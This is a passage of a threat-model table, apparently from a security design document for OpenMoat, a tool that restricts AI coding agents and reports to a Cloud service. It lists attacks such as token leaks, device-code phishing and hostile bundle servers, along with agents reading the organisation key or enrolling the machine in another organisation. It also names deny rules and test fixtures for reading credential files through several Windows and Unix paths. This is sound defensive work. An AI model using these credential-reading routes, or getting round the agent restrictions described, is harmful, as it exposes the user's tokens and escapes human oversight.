| The machine token reaches another server through the approvals channel (C5) | The `console` channel asks `CloudCredential::bearer_for` on every request: the same matcher as the witness row below | the CLI's `remote/channels/console/tests.rs`: `the_machine_token_goes_only_to_the_enrolled_api` | As for the witness |
| A compromised Cloud widens a machine through a team bundle (C4) | The descriptor names only files inside the bundle: a `BundlePath` is relative, with no `..`, no leading `/` and no `\`, and ends in `.yaml` or `.sig`. The descriptor is not trusted: the manifest's signature and digests decide | `every_check_accepts_what_its_pattern_matches` and `no_identifier_takes_a_path_a_host_name_or_a_command` (`src/tests/shapes.rs`); the fuzz target's round trip of `TeamBundleDescriptor` | Signature, digests, serial and never-widen are `openmoat team update`'s checks (ADR-119); what the `--from <url>` fetch adds is in §8.1 |
| A malicious organisation administrator | None beyond the above: the administrator is inside the organisation's trust | — | They can test guesses against their own machines' hashes, sign a bundle (which still only narrows, ADR-119), and approve as an allowed approver. They cannot turn on full text or enrol a machine: both need a person at that machine (ADR-152 decisions 5 and 6), once those commands exist |
| A compromised Cloud sends malformed messages | Every message is read through types with fixed-shape strings and closed objects. A value of the wrong shape is refused, and a shaped string's error never repeats the refused text | `a_rejected_value_is_not_echoed_in_the_error`; the `protocol_messages` fuzz target (an approval answer, a team bundle descriptor, the enrolment answers and the witness text must never panic, and must write back to the same value) | — |
| A downgraded or unknown protocol version | `v` is read before the body (`Version::check_message`). A receiver reads its own minor version and the one before it. Another major version is refused, and so is a sender more than one minor version behind or ahead (`Version::accepts`, `negotiate`) | `src/tests/version.rs` | A downgrade by one minor version is allowed by design, and v1.0 has no older minor version. The version is not signed: its integrity is the transport's |
| A compromised Cloud learns which agents and config files a machine has, and from them where its files are (C1) | v1.3's inventory (ADR-172) is closed lists, counts and booleans. A config file is named by its host spec's base name, a `SpecFileName`, built only from a `&'static str` (the host specs' constants) and shaped without `/` or `\`, never `.` or `..`; a moved config directory is `moved: true`, never where it went; `ConfigFile` refuses unknown fields and has no `project` scope. Its digest is a `ConfigDigest`, HMAC-SHA-256 under the organisation key with its own domain prefix, cleared unless `identities` is on. A snapshot lists at most 64 agent entries (`MAX_AGENTS`) of 16 files each, and a machine sends at most 64 KiB | `src/tests/v1_3.rs`: `a_spec_file_name_takes_no_path_or_separator`, `a_config_file_takes_no_path_field_and_no_project_scope`, `config_digests_need_the_identities_group`, `a_config_digest_is_keyed_and_domain_separated`, `an_inventory_over_the_agent_or_config_limit_is_refused`; `src/tests/shapes.rs` | Cloud learns which agents are installed, which well-known files exist, and whether a directory was moved. Edit times, rounded down to the minute, say when a person changed a config. The sender is the Cloud sink (§8.1) |
| A 1.2 Cloud receives 1.3 fields | `Limit::before_1_3` clears every 1.3 field of each agent for a receiver at 1.2 or older, through `Message::written_for`; a 1.2 receiver refuses a 1.3 `v` before reading the body | `src/tests/v1_3.rs`: `a_1_3_inventory_written_for_1_2_has_none_of_the_additions`, `a_1_2_receiver_refuses_a_1_3_message_by_its_version`, `the_1_0_inventory_still_reads_as_1_3` | — |
| A compromised Cloud learns a key that signs the machine's checkpoints (C1) | v1.4's `audit.verifier_key` (ADR-179) is an `AuditVerifierKey`: the C2SP verifier key `openmoat.dev/audit/<16 hex>+<key id>+<base64(0x01 \|\| Ed25519 public key)>`, refused unless its name and key id are the ones its key gives. It holds 32 bytes of public key; the signing key file's seed has neither the name nor the shape. A 1.3 or older receiver is written none of it (`Limit::before_1_4`) | `src/tests/v1_4.rs`: `a_verifier_key_is_one_whose_name_and_key_id_its_key_gives`, `a_1_4_inventory_written_for_an_older_receiver_has_no_verifier_key`, `a_1_3_receiver_refuses_a_1_4_message_by_its_version`; the CLI's `the_verifier_key_goes_only_to_a_cloud_that_reads_1_4` | Cloud learns the log's public key and so can check its checkpoints; it is in no group of `share:`. A stolen machine token can replace the key Cloud holds through the inventory, which Cloud is to show as a key change (ADR-179) |
| The machine token reaches a witness other than the enrolled Cloud's (C5) | The CLI adds `Authorization` to a witness request only when its endpoint has the scheme, host (any case) and port of the API recorded at enrolment and a path under that API's path with no `.`, `..` or `%2e` segment; the check runs on every request. The token is held in zeroed memory, `CloudCredential`'s `Debug` shows only the host, and a post error names a header, never its value | the CLI's `audit_witness/cloud/tests.rs`: `the_cloud_witness_gets_the_machine_token`, `any_other_witness_gets_no_token` (another host, `cloud.example.evil`, another port, http against https), `the_token_is_never_printed`; `the_machine_token_goes_over_the_network_to_the_cloud_witness_only` | A server on the Cloud's own origin, outside its witness path, that the person names as a witness receives the token; it is the same server the token is already sent to |
| A network attacker reads or changes messages (C1–C5) | None: the crate opens no connection | — | TLS and certificate checks are the transport's. The Cloud sink is to use the same verified `POST` as live delivery (`openmoat-proxy`'s `Poster`, ADR-081), and it is still to be built |
| Device-code phishing: someone sends the person the code of a sign-in they started for their own machine, so the person enrols the attacker's machine into the organisation (C5) | `EnrolStart` may carry the machine's own computer name (`hostname`, a `MachineName`), for the consent page to show next to the code. A `MachineName` is 1 to 63 lowercase letters, digits, `-` and `.`, lower-cased by the machine; a shaped string's error never repeats the refused text | `the_computer_name_is_lower_cased_and_shaped`; the `enrol-start` example's round trip | The consent page is Cloud's, and still to be built. The name helps only a person who reads it, and an attacker can give their own machine a name like the victim's |
| The computer name reveals more than it should (C6) | It is the one host name that leaves the machine, and only in `EnrolStart`, never in an event, inventory, approval or bundle message. It names the machine itself, never a host an agent connects to | `the_computer_name_is_carried_by_the_enrolment_start_alone` (only the `enrol-start` schema carries it) | A person's computer name may hold their own name (`alices-macbook`), which Cloud then stores. It is optional in the message, but whether `openmoat cloud enrol` will always send it is that command's decision, still to be built. A rename reaches Cloud only with the next enrolment ([spec: Open items](../spec/protocol/README.md#open-items)) |
| The machine token or device code leaks into output (C5) | `MachineToken` and `DeviceCode` print no part of their value in `Debug` | `the_machine_token_and_device_code_never_show_in_debug_output` | Storing the token owner-only, out of agents' reach, and revoking it from the console are still to be built (ADR-152 decision 6) |

Witness requests and answers are C2SP `tlog-witness` text, and carry no event of the
log: only sizes, proof hashes and the signed checkpoint (ADR-142). A forged or rewritten
log is caught against the machine's own checkpoints, as for any witness.

### 8.1 The Cloud client

`openmoat cloud enrol <org>` signs a machine in with the device-code flow, keeps the
machine token and the organisation key owner-only in `~/.moat/delivery/`, and writes a
Cloud sink into `delivery.yaml` with metadata only, `share: []` and `inventory: true`.
`openmoat audit deliver` sends that sink `DecisionBatch`es, and an `InventorySnapshot`
when it changed or once a day (ADR-172), once a person accepted the file: with
`openmoat doctor --accept`, or, enrolled with `--pair` from Cloud's onboarding page, by
approving there, after which the command accepts the sink it wrote (ADR-163). `openmoat
cloud leave` sends `machine-leave` and removes the sink, the token and the key. Tests
named below are in `crates/openmoat-cli` unless they name another crate; `e2e::cloud`
is `tests/e2e/cloud.rs`.

| Attack | What limits it | Proved by | Still open |
|---|---|---|---|
| An agent reads the machine token or the organisation key (C2, C5) | Both are files under `~/.moat/delivery/`, written owner-only (`0600` in a `0700` directory; the state directory's access list on Windows, ADR-083), which `kernel-self` denies agents to read (`~/.moat/delivery/**`). No command prints either: the token's and the key's `Debug` show nothing, and the batch masks the token's every form | `e2e::cloud::enrol_accept_send_and_leave` (modes, and neither value in any output or batch); the `kernel-self` read fixtures of `~/.moat/delivery/` | An agent outside every hook and sandbox runs with the person's rights and can read any file they can (§5) |
| An agent enrols the machine in its own organisation, or leaves the person's (C1) | `cloud enrol` and `cloud leave` refuse without a terminal or with an agent among their parents (AGENTS §7), and the default policy denies both to agents by name and by path, bare or under a terminal wrapper (`kernel-self`). Enrolling only writes a sink: nothing is sent until a person runs `openmoat doctor --accept`, which asks for the possession code when the gate is on (ADR-117), or, with `--pair`, until the person approves on Cloud's onboarding page, after which the command accepts its own sink; both checks run before any request, with or without `--pair` (ADR-163) | `e2e::human_only::a_human_only_command_started_by_an_agent_is_refused`; `e2e::cloud::enrol_and_leave_refuse_without_a_terminal` (both with `--pair` too); conformance `T9-agent-enrols-the-machine-in-cloud`, `T9-agent-enrols-in-cloud-by-path`, `T9-agent-leaves-cloud-as-moat`, `T9-agent-leaves-cloud-by-path`, `T9-script-wraps-openmoat-cloud-enrol`, `T9-tmux-quoted-openmoat-cloud-leave` | — |
| A phishing code: someone sends the person a code of a sign-in they started (C5) | The terminal shows the code and this computer's name, and asks the person to check that the browser shows both; `EnrolStart` sends the name for the consent page. Cloud's answer must name the organisation the person typed, or the token is revoked and nothing is kept. The privacy screen asks again before anything is kept | `e2e::cloud::enrol_accept_send_and_leave` (the screen's lines); `cloud::tests` | The consent page is Cloud's. A person who confirms a code without reading it still enrols the attacker's machine; the attacker's machine then sends the attacker's own events, not this machine's |
| A downgrade to 1.0 (C1) | The version Cloud wrote at enrolment is kept; every batch is limited to the sink's `share:` and then written for that version, so a 1.0 Cloud receives none of 1.1's or 1.2's fields and a 1.1 Cloud none of 1.2's (ADR-169); `machine-leave` is not sent to a 1.0 Cloud, and the person is told to revoke the token in the console. A Cloud of a newer minor or another major is refused | `openmoat-protocol`: `tests::v1_2::a_1_2_sender_writes_older_receivers_none_of_the_additions`, `tests::v1_1::a_1_1_sender_writes_a_1_0_receiver_none_of_the_additions`, `the_inventory_and_an_approval_request_are_written_for_1_0_too`, `the_share_list_is_checked` | A Cloud that claims 1.0 receives less, never more |
| A malicious endpoint: Cloud answers with another organisation, an endless `pending`, a huge interval, a malformed body, or a new `api` address (C1, C5) | Every answer is read version first, then only the fields its type defines; a shaped string's error never repeats it. Polling stops at the codes' expiry, never later than 30 minutes, waits at least a second, and backs off up to a minute on failures. The sink sends to the address the person named (`--api`, else `OPENMOAT_CLOUD_API`, which only `cloud enrol` reads and only a person at a terminal runs; https only; plain http to this machine only in a debug build), never to the `api` Cloud names. A page address Cloud sends is `https://`, or plain `http://` to this machine only (`localhost`, `127.0.0.1`, `[::1]`: a Cloud a developer runs locally); no other host can follow the loopback name. The sign-in page opens through the platform's opener as one argument, never a shell | `cloud::tests::expiry_stops_the_poll_whether_cloud_says_so_or_not`, `slow_down_keeps_the_longer_interval_for_every_later_poll`, `failures_back_off_and_a_refusal_stops`, `the_api_is_https_and_paths_follow_its_own`, `the_api_is_the_flag_else_the_environment_else_the_default`, `a_local_cloud_page_is_plain_http_to_this_machine_only`; `openmoat-protocol`: `tests::shapes::every_check_accepts_what_its_pattern_matches`; `e2e::cloud::a_refused_or_expired_sign_in_changes_nothing`; the `cloud_client` fuzz target | A Cloud the person chose can still record what the machine sends it: the metadata only, by default |
| The sink sends more than `share:` allows (C1) | `share:` is parsed into closed groups (an unknown or repeated group, or `share_names` without `identities`, is refused, and the file then sends nothing). The batch is built from `openmoat-protocol` types and passed through `Limit::limit` with the sink's groups before it is written; a `DisplayName` can be built only with the proof `Share::parse` makes when `share_names: true`. `delivery.yaml` is pinned: turning a group on needs `doctor --accept` | `openmoat-protocol`: `tests::v1_1::each_group_off_takes_out_only_what_it_adds`, `with_every_group_on_and_names_off_no_text_of_a_call_leaves`, `only_the_share_setting_makes_names_shareable`; `e2e::cloud::enrol_accept_send_and_leave` (the batch carries no path, session id, token or key); the `cloud_client` fuzz target (`share:`) `doctor --accept` names each group a change turns on or off, and `share_names` and `full_text`, before it re-pins, against the copy of `delivery.yaml` the last re-pin kept (`commands::doctor::cloud_share` tests, `e2e::cloud::enrol_accept_send_and_leave`); it names them, it does not ask about them separately. An MCP server's hash and name: `delivery::to_cloud::tests::servers`. `injected_input` taint steps, a repository's display name and shadow matches are not sent yet |
| Analytics carry what agents did or who approved (C1) | The v1.2 items are closed shapes (ADR-169): check time as a number; a cache-write count as a number; an answer as a `RequestHash` (HMAC under the organisation key, domain `openmoat-cloud-request-v1`), a channel from a closed list, an outcome, two times and rule ids, with no field for the approver. `check_time` and `answers` are off until listed; `openmoat cloud enrol` asks once, no by default, and only `y` or `yes` lists them | `openmoat-protocol`: `tests::v1_2::an_answer_carries_no_text_and_no_approver`, `check_time_and_answers_each_need_their_group`, `a_request_hash_is_keyed_and_domain_separated`; `openmoat-audit`: `held_answers::tests::an_answer_is_recorded_beside_its_event_and_read_back`; `commands::cloud::tests::pair::a_yes_to_analytics_shares_its_groups_and_nothing_else`; `e2e::cloud::analytics::a_yes_to_analytics_sends_check_time_sessions_and_token_totals` | Rule ids name what the policy names. The answer table is outside the hash chain: whoever can write the audit database can change it, as for the package marks; it feeds analytics only, never a decision |
| A compromised Cloud with access to its key-management service tests guesses against command and session hashes (C2), `cloud_held` only | Personal and Teams organisations' keys are made by Cloud, kept encrypted at rest under a KMS key whose policy lets only the enrolment endpoint decrypt it, never used by any service, and sent only in the answer to a confirmed device-code sign-in over TLS (ADR-156). The privacy screen says, before anything is kept, that Cloud holds the key. `--org-key`, or an administrator's system file, wins over Cloud's key | `openmoat-protocol`: `tests::v1_1::the_enrolment_answer_says_who_holds_the_key` (the key never in `Debug`); `cloud::tests::the_organisation_key_comes_from_the_override_the_system_file_or_cloud`; `commands::cloud::tests::the_screens_follow_the_sign_in` (the line, and the key never shown) | Whoever controls Cloud and its KMS can decrypt the key and hash guessed commands. Business and Enterprise (`customer_held`) avoid it: Cloud never has the key |
| A `customer_held` key is missing, readable by others, or planted (C2) | The machine reads it only from `--org-key` or the fixed system path (`/Library/Application Support/OpenMoat/org.key`, `/etc/openmoat/org.key`, `C:\ProgramData\OpenMoat\org.key`); on Unix the file must be owner-only in a folder no one else may write. Without it, enrolment stops with the fix and revokes the token. `kernel-self` denies agents reading the macOS and Linux system paths; on Windows `org-key-windows` denies reading or writing `C:\ProgramData\OpenMoat\` (`hook_only`, ADR-034: `kernel-self`'s reads become the OS sandboxes' rules, which take Unix paths only), with `\` or `/`, any drive-letter case and, where file names ignore case, any case; a line naming it through `$env:ProgramData` or `%ProgramData%` needs review | `cloud::tests::the_organisation_key_comes_from_the_override_the_system_file_or_cloud` (a file readable by others is refused); `commands::cloud::tests::a_company_key_must_be_on_the_machine`; `e2e::cloud::a_company_key_is_read_from_the_system_file_or_refused`; conformance `T9-read-system-org-key-macos`, `T9-cat-system-org-key-linux`, `T9-read-cloud-org-key-copy`, `T9-read-system-org-key-windows`, `T9-read-system-org-key-windows-backslashes`, `T9-read-system-org-key-windows-other-case`, `T9-cat-system-org-key-windows`, `T9-get-content-system-org-key-windows`, `T9-copy-system-org-key-folder-windows`, `T9-replace-system-org-key-windows`, `T9-get-content-org-key-through-env-programdata`, `T9-type-org-key-through-percent-programdata` | Writing the system paths needs administrator rights, which an attacker with them uses for worse. On Windows there is no mode check, and the rule is the hook's alone: a program a sandboxed command starts (not a command naming the path) can read the key unless the administrator's access list keeps it from the person's account |
| A pairing code is read from shell history or the screen and reused (C5) | `openmoat cloud enrol <org> --pair <code>` (ADR-163) puts the code in the shell's history. Cloud makes it for the person signed in to the onboarding page; it works once, for ten minutes, and the first `EnrolStart` that names it uses it up. Using it up enrols nothing: the terminal and the page both show the sign-in's own user code and the computer's name, and Cloud gives a token and the key only after the person approves there (ADR-174). A start with a used, unknown or expired code is refused, and the terminal says so; the code's `Debug` output shows nothing | `openmoat-protocol`: `tests::metadata::the_pairing_code_is_optional_shaped_and_never_shown`; `commands::cloud::tests::pair::a_paired_enrolment_sends_the_code_asks_nothing_and_accepts_the_sink_alone` (the code and the name to compare); `commands::cloud::tests::pair::a_refused_or_expired_pairing_keeps_nothing`; `e2e::cloud::pair::a_bad_or_expired_pairing_code_keeps_nothing`; the `cloud_client` fuzz target | One use, the expiry and the wait for the person's answer are Cloud's to enforce. A code read within its ten minutes, before the person runs it, puts the reader's machine on the page: its code is in no terminal of the person's, whose own run says the code expired and to deny that machine. A person who approves without comparing still enrols it |
| Someone gets the person to run their `--pair` command, joining the person's machine to the other's workspace (C5) | The same class as running any command someone else supplied. The command still refuses without a terminal or under an agent, sends metadata only (`share: []`, full text off, fixed by the CLI, not by Cloud, unless the person at the machine answers `y` to the analytics question, ADR-169), names the workspace it connected to, and `openmoat cloud leave` undoes it | `commands::cloud::tests::pair::a_paired_enrolment_sends_the_code_asks_nothing_and_accepts_the_sink_alone` (the screen names the workspace); `e2e::cloud::pair::a_paired_enrolment_sends_at_once` (the sink is `share: []`, full text off; the batch carries no path, session id, token or key) | Until the person notices, that workspace receives the machine's metadata: agents, tool kinds, verdicts, rule ids, times and keyed hashes |
| Enrolling with `--pair` accepts more than the sink (C1) | Without a `y` and without `doctor --accept`, the command accepts one change: it re-pins `delivery.yaml` only when the file matched its pin before enrolment, only to the exact bytes it wrote (read back, refused if changed), and no other file; drift in the policy, a hook file or anything else stays drift, and the terminal says `openmoat doctor` has other changes to review. It asks for the possession code first when the gate is on (ADR-117) and records the re-pin in the ledger. An agent cannot reach it: the terminal and agent checks run before any request | `integrity::absent::tests::a_written_state_file_is_pinned_alone_and_only_as_written`; `commands::cloud::tests::pair::a_paired_enrolment_sends_the_code_asks_nothing_and_accepts_the_sink_alone`, `a_delivery_file_with_changes_no_one_accepted_is_left_for_doctor`, `without_a_pairing_code_the_question_stays_and_nothing_is_accepted`; `e2e::cloud::pair::a_paired_enrolment_sends_at_once` | A Cloud that answers `enrolled` without its person's approval starts metadata delivery to itself for a machine whose person ran its `--pair` command; the sink it gets is the CLI's, metadata only |
| The sink sends the machine's inventory without the person's consent (C1) | A sink sends the inventory only when it says `inventory: true`, in the pinned `delivery.yaml`. A new enrolment writes it and the privacy screen names it before anything is kept ("Agents on this machine"); a sink enrolled before it existed stays off until a person adds the line and runs `doctor --accept`, which names it (`+ inventory: …`) before it re-pins. Nothing is sent before the file is accepted | `commands::doctor::cloud_share::tests::the_inventory_turned_on_or_off_is_named`; `e2e::cloud::inventory::an_old_enrolment_sends_no_inventory_until_turned_on`; `e2e::cloud::enrol_accept_send_and_leave` (the screen's line) | With `--pair`, the onboarding page, which is Cloud's, shows what Cloud receives; the command accepts the sink it wrote, inventory included |
| The inventory reveals install paths, the home directory or the token (C1, C2) | The snapshot is built from `openmoat-protocol` types only: a config file is a `SpecFileName` (a host spec's base name, no separator) and a `moved` flag, MCP servers are counts and, with `identities`, keyed hashes; no policy error text, no machine name. It is limited to `share:` and written for the version Cloud read at enrolment, sent with the machine token in the header only. The Hosted MCP entry is read for the address `cloud mcp connect` recorded, so a delivery run makes no other request | `e2e::cloud::inventory::an_enrolled_machine_sends_its_agents_and_no_path` (the body reads as `InventorySnapshot` and holds no `/Users`, `/home/`, `~`, home directory, token or key); `delivery::to_cloud::inventory::tests::the_snapshot_carries_no_path_name_or_error_text` | Which agents are installed and when their configs changed |
| A Cloud that refuses the inventory stops decisions (C5) | The inventory's answers move its own fields of the sink's state: `408`, `429` and `5xx` back off, `413` resends without config files then waits for a changed inventory, any other refusal waits 24 hours; only `401`, the token refused, pauses the sink, as it would for decisions | `delivery::cloud_inventory::tests::an_inventory_refusal_never_pauses_decisions`, `inventory_is_sent_when_it_changes_or_once_a_day` | — |
| A Cloud, or an answer replayed from an older one, makes the sink write an older form of its messages, or one newer than this build writes, or the version check leaks the token (C1, C2, C5) | The sink asks Cloud's discovery document (ADR-173) only while its recorded version is below this build's, at most once a day unless a person runs `audit deliver flush` or `inventory --deliver`, with no token, at the API recorded at enrolment, through the delivery client. It raises the record to `CURRENT.negotiate(cloud)`: never above this build's, never across a major, never down; an older version, no version, or no answer changes nothing and never fails the run. `share:` still decides which groups are sent | `delivery::refresh::tests::a_machine_enrolled_at_an_older_version_picks_up_the_newer_one_cloud_reads`, `the_version_never_goes_above_what_this_build_writes`, `the_version_never_goes_down`, `a_cloud_that_does_not_answer_changes_nothing_and_delivery_goes_on`, `it_asks_at_most_once_a_day`; `e2e::cloud::inventory::a_machine_enrolled_at_1_2_sends_1_3_fields_once_cloud_reads_1_3` | A Cloud that is downgraded refuses the newer messages until the person leaves and enrols again; a hostile Cloud can name this build's version, as it could at enrolment |
| Leaving accepts other changes on the way out (C1) | `cloud leave` re-pins `delivery.yaml` only when it matched its pin before; a file with other changes no one accepted is left for `doctor --accept`, and the person is told | `e2e::cloud::enrol_accept_send_and_leave` | — |
| `cloud status --check` sends the token somewhere else, or prints it (C2) | It sends the token only to the API recorded at enrolment (never `OPENMOAT_CLOUD_API` or a flag), in the `Authorization` header of one request with no body, and reads only the status: `2xx` accepted, `401` refused. The output names the answer, never the token | `commands::cloud::tests::status_check_asks_cloud_about_the_token_and_says_what_it_answered` | An agent may run it (it changes nothing); it learns only whether Cloud accepts the token |
| A compromised Cloud, or any server given to `--from`, serves a bundle of its own, a changed, older or endless one, or one that writes outside its folder (C4) | The team's key comes from the person (`--signer`) and is pinned; Cloud never names one. `team/fetch.rs` speaks `https` only (http to this machine in a debug build), follows no redirect, takes at most 1 MiB a file, 32 rule files and 3 minutes in all, and builds each address from a `BundlePath`, so it stays on the descriptor's origin and under its folder. The files go to a private temporary folder, where the check a local folder gets runs: signature, digests, no allow rule, a higher serial. The descriptor must name exactly what the signed manifest names. Any failure leaves the files in force and the lock as they were. A widening waits for the person's `y`, and for the gate's code | `e2e::cloud::team_bundle::hostile::a_hostile_server_installs_nothing`, `…::a_machine_joins_and_updates_from_cloud_and_says_so`, `…::joining_from_cloud_needs_the_persons_key`, `…::a_widening_update_and_leaving_ask_for_the_gates_code`; `team::fetch::tests`; `openmoat-proxy`'s `a_file_is_read_up_to_its_limit_and_before_its_deadline` | Cloud can withhold a newer bundle, or offer it to some machines only: a bundle has no expiry. A stolen team key is ADR-119's limit |
| A scheduled fetch installs a bundle without a person, or what waits is swapped (C4) | `--fetch-only` writes only `~/.moat/team/pending/`, which `kernel-self` keeps agents from writing and no policy load reads. `team update` needs a terminal and no agent among its parents, and verifies the waiting bundle again from its signature on. An agent is denied `team update` with any arguments | `e2e::cloud::team_bundle::fetch_only_changes_no_rule_and_a_person_installs_what_waits`; fixtures `T9-agent-joins-a-team-from-a-url`, `T9-agent-fetches-a-team-bundle` | — |
| Fetching a bundle sends the machine token to another server, or tells Cloud about a bundle that is not its own (C1, C5) | Each request asks `CloudCredential::bearer_for`, the witness row's matcher in §8, so another address gets no token. A `TeamApplyReport` goes only to the enrolled Cloud, only about a bundle fetched from it, and only when the accepted sink's `share:` lists `team`. It holds a reason code, never an error's text | `e2e::cloud::team_bundle::the_token_and_the_reports_stay_with_the_enrolled_cloud`, `…::a_drifted_machine_fetches_nothing_and_says_so` | A stolen token can send false reports (ADR-153): the console's view is a claim, `openmoat inventory --check` on the machine is the check |
| Cloud cannot be reached when the person leaves (C5) | Everything local is removed anyway, and the person is told the token stays valid until someone revokes it in the console | `cloud::tests` (the fake's failing leave) | The token stays valid at Cloud until revoked there |
| An agent points itself, or the other agents, at an MCP server of its choosing through `openmoat cloud mcp connect` (ADR-170) | `connect` writes agents' MCP files, so it is a person's: it refuses without a terminal or with an agent among its parents, asks for the authenticator code when the gate is on (ADR-117), and the default policy denies it to agents by name and by path (`kernel-self`). It re-pins only the entry it wrote (and a file the lock pins whole, refused when that file changed since it was accepted), never another change nobody accepted; a definition with an unaccepted change is refused. An entry an agent writes by hand is a new definition, held until a person accepts it (ADR-026) | `e2e::human_only::a_human_only_command_started_by_an_agent_is_refused`, `e2e::mcp_cloud::connect_adds_the_entry_backed_up_and_pinned_and_uninstall_takes_it_out`, conformance `T9-agent-connects-the-hosted-mcp-server` | — |
| A Cloud, or whoever answers for it, names another MCP address, or none (C1, C5) | The address must be an https origin (no path, query or user) or nothing is written. `null` is an error naming `OPENMOAT_CLOUD_MCP`. A self-hosted Cloud that cannot be asked is an error: only OpenMoat's own Cloud falls back to `https://mcp.openmoat.dev`, and a self-hosted address is never guessed. The discovery request carries no token and goes through audit delivery's client (system roots, no link-local or metadata addresses). No token or header is written to any agent's file: each agent signs the person in through the browser | `cloud::discovery::tests`, `e2e::mcp_cloud::a_cloud_without_hosted_mcp_or_out_of_reach_self_hosted_is_an_error_and_nothing_is_written` | The enrolled Cloud chooses the address its agents use; a person who distrusts it sets `OPENMOAT_CLOUD_MCP` |
| `connect` overwrites a server of the person's (C5) | An existing `openmoat` entry that reaches the address is `already connected` and nothing is written; one that reaches anything else (`openmoat mcp serve`, another address) is refused and left as it is. Each file is backed up before its first change; `uninstall` takes the entry out only while it still reaches the address it was added with | `mcp::add::tests`, `e2e::mcp_cloud::an_openmoat_entry_of_the_persons_own_is_refused_and_left_alone` | — |
| The v1.1 groups carry more than `share:` says, or text (C1) | Each group's part is worked out only when the group is on and Cloud reads 1.1; then the batch is limited and written for Cloud's version as before. Sessions send a closed-list cause (the host's string is mapped, never passed through) and two booleans; taint steps a kind and a rule id; identities a keyed repository hash from the `origin` remote, read as text without running git, and a keyed hash of an MCP call's server name (the name itself, masked and shaped, only with `share_names`; never the tool's); usage a shaped `ModelName` and numbers. The transcript is opened only with `usage` on, for a session id of plain characters, and parsed into an answer's id, model and numbers alone; `delivery/usage.json` keeps offsets, ids, model names and numbers (ADR-167) | `delivery::to_cloud::tests::each_group_on_adds_its_part_and_nothing_else`, `…::with_every_group_off_the_batch_is_metadata_only_and_no_transcript_is_read`, `…::servers::a_server_is_sent_as_a_hash_with_identities_and_by_name_only_with_names_too`, `…::servers::a_name_the_protocol_refuses_or_no_rule_would_match_is_left_out`, `delivery::to_cloud::usage::tests::a_prompt_never_leaves_the_transcript`, `…::a_session_id_that_is_not_plain_reads_no_file` | A hostile project can set a 64-character model name (ADR-153). Timing: when a person worked, and with which model. Taint steps are classified under the policy in force when the batch is sent, which may differ from the one that decided the call |
| CI's merge check result (`check-diff --deliver`, ADR-153 decision 9) carries the change itself: a path, a line or a reason (C1) | The `check-diff-report` message holds counts per verdict, a widening count, rule ids with counts, the policy file's SHA-256, the time and a keyed repository hash; every object refuses other fields. It is built from the findings' levels and rule ids alone; a rule id the protocol's shape refuses is left out | `commands::policy::diff::deliver::tests::the_report_holds_counts_and_rule_ids_and_nothing_of_a_finding`; `e2e::check_diff::deliver::the_result_goes_to_cloud_as_counts_with_the_ci_token` | Which rules fired, and when, tells Cloud what kind of change a repository saw |
| CI sends without the repository's consent, or a pull request turns sending on or points the token at its own server (C1, C5) | It sends only when the delivery file names a Cloud sink whose `share:` lists `check_diff`; otherwise no variable is read and nothing is sent. The file is in the repository, reviewed as a workflow change is; with `--base`, a relative path is read as the base revision has it, as the policy files are, so the change under review cannot add the file, list `check_diff` or change the sink's URL | `…::a_file_that_does_not_list_check_diff_reads_no_variable_and_sends_nothing`; `e2e::check_diff::deliver::a_file_without_check_diff_sends_nothing_and_says_why`, `…::the_change_under_review_cannot_turn_sending_on` | Without `--base` (a diff on stdin) or with an absolute path, the file is read from disk as it is. On GitHub, a `pull_request` from a fork gets no secrets; a workflow that runs a pull request's own code with secrets hands them over whatever OpenMoat does |
| The CI secrets leak: the token or the repository key (C2, C5) | Both come from environment variables the CI's secret store sets, never from the file; neither is repeated in output or in `Debug`; the token goes only in the `Authorization` header to the sink's URL, over https (plain http to the machine itself only in a debug build), through the client every Cloud request uses. CI holds the repository key, derived from the organisation key with HKDF, never the organisation key | `…::a_missing_or_bad_variable_is_named_and_nothing_is_sent`; `e2e::check_diff::deliver::cloud_refusing_is_one_line_and_leaves_the_exit_code`; `openmoat-protocol`: `tests::v1_1::hkdf_matches_rfc_5869_and_the_repository_key_its_vector` | A leaked token can send false results for the organisation until it is revoked in Cloud; a leaked repository key lets its holder test guessed repository names (ADR-153), nothing more |
| Delivery changes the check's outcome (C1) | The exit code is check-diff's own whatever delivery does; a result not sent is one line on stderr, never an error | `e2e::check_diff::deliver::a_missing_variable_is_named_and_nothing_is_sent`, `…::cloud_refusing_is_one_line_and_leaves_the_exit_code` | — |
